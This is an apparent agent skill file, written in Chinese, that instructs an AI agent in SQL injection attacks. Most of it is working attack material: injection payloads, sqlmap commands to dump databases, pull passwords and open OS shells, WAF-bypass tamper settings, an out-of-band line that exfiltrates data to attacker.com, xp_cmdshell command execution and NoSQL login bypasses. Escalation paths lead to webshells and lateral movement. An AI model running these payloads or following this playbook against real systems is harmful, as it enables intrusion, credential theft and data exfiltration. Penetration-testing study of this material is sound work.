---
name: sql-injection
description: |
  SQL 注入方法学与利用决策树。覆盖注入点定位（参数/Header/JSON/Cookie）、类型判定
  （联合/报错/盲注布尔/时间/OOB DNS/堆叠/二阶/NoSQL）、sqlmap 收口流程（level/risk/tamper 选型、
  --technique/--second-order、--dump/--os-shell 风险与回显）、WAF 下与 ffuf-skill/payloads-all-the-things
  tamper 速查。触发场景：目标存在用户输入进 SQL 查询、SQL 报错回显、参数加 `'`/`"` 出现异常、
  布尔/时间盲注判定、需要 sqlmap 自动化、需要绕 WAF 跑注入、联合查询 UNION 拆列、
  堆叠注入执行多条、NoSQL（MongoDB）注入、二阶注入（存入再触发）时使用。
---

# SKILL: SQL Injection — 方法与决策树

你处理的是"目标某处用户输入进了 SQL，如何用最短路径确认注入并拿到数据/RCE"。

**核心原则**：手工确认 → sqlmap 收口。不要全程手工拆库（慢且易错），也不要 sqlmap 盲跑（误报+触发 WAF）。先手工判定注入点与类型，再用 sqlmap 对该点定向跑。

---

## 0. QUICK START

```text
单引号探测:    id=1'              → 报错/异常 = 可能注入
双引号探测:    id=1"              
数字型布尔:    id=1 AND 1=1--  vs  id=1 AND 1=2--   → 内容差异 = 布尔盲注
时间盲注:      id=1 AND SLEEP(5)--  → 延迟5s = 时间盲注
联合查询:      id=-1 UNION SELECT 1,2,3--           → 显位
报错回显:      id=1 AND extractvalue(1,concat(0x7e,version()))  → 报错带数据
```

---

## 1. 注入点决策树

```
用户输入进了哪里？
├─ URL 参数 / 表单 GET & POST      → sqlmap -u / --data
├─ HTTP Header (UA / Referer / Cookie / X-Forwarded-For)
│   └─ sqlmap --headers / --cookie / -p "User-Agent" --level>=3
├─ JSON / XML body                 → sqlmap --data='{"a":"*"}'  (* 标注入点)
├─ 路径参数 (/user/123)            → sqlmap -u "http://t/user/*"  星号定点
├─ 二阶注入 (存入数据库、别的页面触发)
│   └─ sqlmap --second-order "http://t/profile"  (响应在另一页判定)
└─ NoSQL (MongoDB Express): {$gt:""}, $where, JS injection
    └─ 不走 sqlmap，手工 NoSQL payload
```

## 2. 类型判定矩阵

| 现象 | 类型 | sqlmap --technique |
|---|---|---|
| 显位数字回显 (UNION SELECT 1,2,3 的 1/2/3 出现) | UNION 联合 | `-T U` |
| 报错带出 version()/user() | 报错注入 | `-T E` |
| AND 1=1 vs 1=2 内容不同 | 布尔盲注 | `-T B` |
| SLEEP(5) 真延迟 | 时间盲注 | `-T T` |
| fseek/BENCHMARK 变化但无显/报错 | 时间盲注 | `-T T` |
| 任一条目可触发 DNS 查询 (OOB) | OOB 盲注 | 需 Burp Collaborator，sqlmap `--dns-domain` |
| `;` 后多条语句执行 | 堆叠注入 | sqlmap 不自动跑堆叠，手工 `; EXEC ...` |
| 输入存库后在另一页触发 | 二阶 | `--second-order` |

---

## 3. sqlmap 收口流程

```bash
# 1. 定点探测（已知注入点，最快）
sqlmap -u "http://t/item?id=1" -p id --batch --level 3 --risk 2

# 2. 自动取库
sqlmap -u "http://t/item?id=1" -p id --batch --dbs

# 3. 取表 → 取列 → dump
sqlmap -u "http://t/item?id=1" -p id --batch -D users -T accounts --dump

# 4. 高级
sqlmap -u "..." --os-shell          # 拿系统 shell（需 INTO OUTFILE/UDF/堆叠，风险高）
sqlmap -u "..." --current-user --current-db --passwords   # 凭据
sqlmap -u "..." --sql-shell         # 任意 SQL（备注：出网只读优先，写操作留痕）
```

### level / risk 选型

| 场景 | level | risk | 说明 |
|---|---|---|---|
| 常规参数测试 | 1-2 | 1 | 默认，快 |
| Header/Cookie 注入 | **3+** | 1 | level 3 才测 UA/Cookie |
| 已知能堆叠 / 想测危险函数 | 3 | **2-3** | risk 2 加 OR+报错，risk 3 加 stacked |
| WAF 在前 | 3 | 1 | 配 tamper，别高风险 |

### WAF 下：先 FFUF/PAT 找 tamper 再跑

```bash
# 看 payloads-all-the-things 的 SQL Injection/Intruder + tamper 列表
# 常用 tamper 组合（按 WAF 类型）：
sqlmap -u "..." --tamper=space2comment             # 空格转 /**/
sqlmap -u "..." --tamper=between,charunicodeencode # Cloudflare/ModSecurity 通用
sqlmap -u "..." --tamper=charencode,modsecurityversioned  # 针对 ModSecurity
# 多个 tamper 逗号串，自动依次应用
```

---

## 4. 手工关键 payload

### UNION 拆列（确定列数与显位）
```text
ORDER BY 1--  (递增 2,3,... 直到报错 = 列数)
-1 UNION SELECT 1,2,3--          (标记哪些列回显)
-1 UNION SELECT version(),user(),database()--  (拿信息到显位)
```

### 报错注入（MySQL）
```text
extractvalue(1, concat(0x7e, (select version())))
updatexml(1, concat(0x7e,(select user())), 1)
exp(~(select * from (select user())a))      # mysql 5.5-5.7 exp overflow
```

### 时间盲注（不回显不报错）
```text
IF(1=1,SLEEP(5),0)
BENCHMARK(5000000,MD5(1))                   # 无 SLEEP 时
```

### OOB DNS 回连（Blind 且无时间差异）
```text
LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.attacker.com\\a'))  # MySQL Windows UNC
SELECT ... INTO OUTFILE '\\\\attacker\\share'                     # 文件外带
```

### 堆叠（MySQL 默认关，MSSQL/PG 默认开）
```text
; EXEC xp_cmdshell 'whoami'              # MSSQL 经典
; INSERT INTO users VALUES(...)           # PG/MySQL 堆叠
```

### NoSQL（MongoDB）
```text
{"username":{"$gt":""}}                  # 绕过登录（$gt 空串命中所有）
{"username":"admin","password":{"$ne":"x"}}
{"$where":"this.username=='admin'"}
```

---

## 5. 利用升级路径

```
拿到数据 ?
├─ 只读足够（凭据/数据/源码泄露）→ Level 3: 敏感数据获取，document_finding
├─ 想 RCE:
│   ├─ MySQL: SELECT INTO OUTFILE '/var/www/html/x.php'  写 webshell → file-upload-to-rce
│   ├─ MySQL: UDF (lib_mysqludf_sys) → 直接 sys_exec
│   ├─ MSSQL: xp_cmdshell → 直接命令执行 → remote-cmd-execution
│   ├─ PostgreSQL: COPY ... TO / FROM PROGRAM → 命令执行
│   └─ Oracle: DBMS_JAVA.RUNJAVA / 外部过程
└─ 拿到凭据 → 弱口令横向 → intranet-pentest
```

---

## 必须避免的坑

1. **不要全程 sqlmap 盲跑** — —level 5 --risk 3 默认开会产生大量危险 payload，先定点低 level 探明类型再收口。
2. **不要忽略 Header/Cookie 注入** — —level 默认 1 不测 Header，遇到参数无掘要升到 3+。
3. **报错注入不要只看 SQL 报错** — 有些应用把报错吞了转 500，要靠布尔/时间二判。
4. **不要堆叠当成联合** — MySQL 默认禁堆叠（`mysqli_query` 单语句），堆叠多见于 MSSQL/PG/部分 PDO。
5. **NoSQL 别用 sqlmap** — sqlmap 对 MongoDB 支持有限，手工 `$gt/$ne/$where`。
6. **OOB 需要出网 DNS** — 内网靶机不出网时 OOB 无效，回退时间盲注。
7. **--os-shell 留痕大** — INTO OUTFILE 写文件、UDF 注册都有 DBA 痕迹，授权 SRC 点到即止优先只读。

## Reference 文件使用指南

不要默认全读。按需定位 1 个文件 `read`。

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| sqlmap level/risk/tamper 选型表 + 二阶/OOB 命令 | `references/sqlmap-workflow.md` | 准备跑 sqlmap；WAF 下选 tamper；二阶注入 |
| 注入指纹正则 + 盲注判定矩阵 + 各 DBMS payload 差异 | `references/injection-detection.md` | 手工判定注入点/类型；跨 DBMS（MySQL/MSSQL/PG/Oracle/SQLite） |
| 本地 PAT 语料 SQL Injection 完整 payload 库 | `../payloads-all-the-things/references/SQL Injection/README.md` | 需要某 DBMS 某类型的完整 payload 速查 |

## 与其他 skill 的关系

- 写文件落 webshell / 上传利用 → `file-upload-to-rce`、`php-payload-builder`
- 拿 RCE 后命令执行规范 → `remote-cmd-execution`
- 凭据横向 / 内网 → `intranet-pentest`
- 已知产品（Joomla/WordPress/某 OA）SQLi → 先走 `known-product-exploit` 查 nuclei 模板
- WAF 绕过通用清单 → `pentest-playbook/references/waf-bypass.md`
- 全方法学路由 → `pentest-playbook`
